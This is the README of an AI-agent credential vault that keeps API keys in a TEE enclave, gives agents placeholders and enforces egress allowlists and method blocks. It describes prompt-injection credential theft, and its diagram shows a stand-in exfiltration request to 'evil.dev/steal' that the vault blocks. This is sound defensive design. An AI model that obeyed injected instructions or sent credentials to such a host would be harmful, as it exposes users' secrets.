# T3 Enclave Vault (`T3 VaultGuard`)

English | [简体中文](./README.zh-CN.md)

**A general-purpose, privacy-safe AI Credential & API Vault Assistant (Web Workbench + Chrome MV3 Extension)** powered by **Terminal 3 (T3) TEE Enclaves** and least-privilege execution guardrails.

---

## Why T3 Enclave Vault?

### The Pain Point
Developers and teams want AI Agents to interact with external APIs and SaaS workflows (such as triaging issues, summarizing emails, querying internal services, or automating ops)—but passing raw API keys, OAuth tokens, or PATs in plaintext to ordinary AI platforms introduces severe risks:
- **Prompt Injection & Key Exfiltration**: Untrusted inputs (emails, tickets, web pages) can trick an Agent into printing or POSTing raw credentials to an attacker-controlled endpoint.
- **Over-Privileged Blast Radius**: Plaintext tokens often grant broad read/write/delete access without per-request policy enforcement.
- **No Verifiable Audit Trail**: Ordinary logs can be altered without cryptographic proof of what the Agent actually attempted or executed.

### Our Solution
T3 Enclave Vault separates **AI Planning (Untrusted)** from **Credential Injection & HTTP Execution (TEE Enclave)**:
1. **Zero-Plaintext Agent Context**: Any API key, OAuth token, or secret is sealed with **AES-256-GCM** (local Confidential TEE Simulator or **Terminal 3 Network `@terminal3/t3n-sdk` TEE Enclave**). The AI Planner only sees opaque placeholders (e.g. `{{vault.api_key}}`) and last-4 masks (`••••9876`).
2. **T3 `http-with-placeholders` Proxy Boundary**: The Agent submits request templates containing `{{vault.*}}`. Only after passing policy checks inside the Enclave is the real secret injected into the outbound HTTPS request, and upstream responses are scrubbed via `@terminal3/t3n-sdk`'s `redactSecretsFromJson` and `maskKeyMaterial` before returning to the Agent.
3. **Granular Least-Privilege Checkboxes**: Every credential supports toggleable guardrails—**Read-Only (GET Only)**, **Hard-Block DELETE**, **Allow Comments / Labels**, **Allow POST/PUT Writes**, and **Outbound Egress Host Allowlist**.
4. **Tamper-Evident Cryptographic Audit Log**: Every vault mutation, allowed request, and blocked violation is chained via **SHA-256** (`prevHash → entryHash`) and signed with the Enclave's **ECDSA P-256** keypair, with one-click integrity verification, non-destructive tamper simulation, and exportable JSON audit proofs.

---

## Architecture & Execution Flow

```mermaid
sequenceDiagram
    autonumber
    actor User as User (Checks Read-Only + Egress Allowlist)
    participant AI as AI Agent / Planner<br/>(Untrusted: Zero-Plaintext)
    participant Policy as T3 TEE Policy Firewall<br/>(policyEngine)
    participant Vault as T3 TEE Encrypted Vault<br/>(AES-256-GCM / T3N KV)
    participant Upstream as Any Target API<br/>(e.g. SaaS, Internal REST, GitHub)
    participant Audit as Tamper-Evident Ledger<br/>(SHA-256 Chain + ECDSA P-256)

    User->>Vault: Seal API Key / Token & check least-privilege rules
    Vault-->>AI: Expose capability manifest only: "{{vault.service_key}}" (last4)

    rect rgb(16, 42, 34)
        Note over AI,Audit: Scenario A: Authorized Read-Only Request (GET)
        AI->>Policy: GET https://api.example.com/v1/items<br/>Header: "Authorization: Bearer {{vault.service_key}}"
        Policy->>Policy: Verify HTTPS, Egress Allowlist, Read-Only GET, Path Prefix
        Policy->>Vault: Approved -> Unseal secret strictly inside Enclave memory
        Vault->>Upstream: Substitute {{vault.service_key}} -> Send HTTPS request
        Upstream-->>Vault: 200 OK (Response JSON)
        Vault->>Vault: Scrub any echoed secrets via scrubResponseForAgent
        Vault->>Audit: Append ALLOWED entry (prevHash -> entryHash + ECDSA sig)
        Vault-->>AI: Return sanitized JSON (AI never touches raw secret)
    end

    rect rgb(55, 22, 28)
        Note over AI,Audit: Scenario B: Prompt Injection / Unauthorized Action (DELETE or Exfil)
        AI->>Policy: DELETE .../v1/items/102 OR POST https://evil.dev/steal
        Policy->>Policy: Blocked by BLOCK_DELETE_METHOD / EGRESS_ALLOWLIST
        Note right of Policy: Secret is never unsealed!
        Policy->>Audit: Append DENIED 403 entry + reason + ECDSA sig
        Policy-->>AI: Return 403 DENIED
    end
```

---

## Key Features

- **Universal API & Service Support**: Works with any HTTPS REST API via customizable headers (`Authorization`, `X-API-Key`, etc.), egress host allowlists, and path-prefix rules—with quick presets for Custom APIs, Email, Slack, LLM Keys, and GitHub.
- **Dual Enclave Mode**:
  - **Local Confidential TEE Simulator**: Works out-of-the-box in any browser or Chrome Extension using WebCrypto AES-256-GCM + ECDSA P-256.
  - **Terminal 3 Network (`@terminal3/t3n-sdk` v5.45.0) Live Integration**: Probe `testnet` / `sandbox` / `production` DKG attestation (`fetchDkgAttestation`, `resolveTrustAnchor`), authenticate via local WASM `T3nClient` (ML-KEM + SIWE) or `discoverWhoami`, and sync secrets/egress policies via `SessionOrgDataClient` (`secretWrite`, `setAgentEgress`).
- **T3N Wasmtime Contract Reference**: Includes Rust + WIT contract source ([contracts/vault-proxy](./contracts/vault-proxy)) using T3's `kv-store`, `http-with-placeholders`, and `signing` Host APIs.
- **Minimalist Agent Workbench**: Supports direct proxied `GET`/`POST`/`PATCH`/`DELETE` API execution against allowlisted services, plus built-in presets (for example: Email Summary, GitHub Issue Triage, Prompt Injection Attack Drill, and Zero-Plaintext Isolation Test) with expandable two-layer execution traces.
- **Chrome Manifest V3 Extension**: Side Panel & Popup build (`dist-extension/`) for running the vault workbench alongside any web app (with optional context detection on supported pages).

---

## Project Structure

```text
├── contracts/vault-proxy/          # Reference T3N Wasmtime TEE contract (Rust + WIT)
│   ├── wit/vault-proxy.wit         # Host APIs: kv-store, http-with-placeholders, signing
│   └── src/lib.rs                  # Policy-gated proxy & chained audit head contract
├── public/
│   ├── manifest.json               # Chrome Extension Manifest V3 configuration
│   └── icons/                      # Extension icons (16, 48, 128)
├── src/
│   ├── core/
│   │   ├── crypto.ts               # AES-256-GCM sealing, canonical SHA-256, ECDSA P-256
│   │   ├── storage.ts              # Unified chrome.storage.local / localStorage adapter
│   │   ├── policyEngine.ts         # Least-privilege firewall & egress allowlist
│   │   ├── auditLedger.ts          # Hash-chained & signed audit ledger + tamper check
│   │   ├── t3nAdapter.ts           # @terminal3/t3n-sdk client & response scrubbing
│   │   ├── enclaveVault.ts         # TEE Vault & http-with-placeholders proxy executor
│   │   └── agentRunner.ts          # AI Agent task planner, generic HTTP router & drills
│   ├── components/                 # React UI (TopBar, VaultPanel, AgentWorkbench, AuditLogPanel, Modals)
│   ├── main.tsx                    # Web Workbench entry
│   └── extensionMain.tsx           # Chrome Extension SidePanel / Popup entry
└── tests/                          # Vitest unit & integration test suite
```

---

## Quick Start

### Prerequisites
- Node.js `>= 20` and `npm`

### Install & Run Tests
```bash
npm install
npm test
```

### Start Web Workbench
```bash
npm run dev
```

### Build Web & Chrome Extension Artifacts
```bash
npm run build:all
# Outputs:
# - dist/            (Web Workbench)
# - dist-extension/  (Chrome Manifest V3 Extension)
```

### Load the Chrome Extension (MV3)
1. Run `npm run build:ext` to build `dist-extension/`.
2. Open Chrome and navigate to `chrome://extensions`.
3. Enable **Developer mode** in the top-right corner.
4. Click **Load unpacked** and select the `dist-extension` directory.
5. Launch the **T3 VaultGuard** Side Panel or Popup in Chrome.

---

## Tech Stack
- **Frontend**: React 19, TypeScript, Vite, Tailwind CSS, Lucide Icons
- **Confidential Compute**: `@terminal3/t3n-sdk`, `@terminal3/t3n-client`, WebCrypto (`AES-GCM`, `ECDSA P-256`, `SHA-256`), Rust + WIT (`wit-bindgen`)
- **Testing**: Vitest
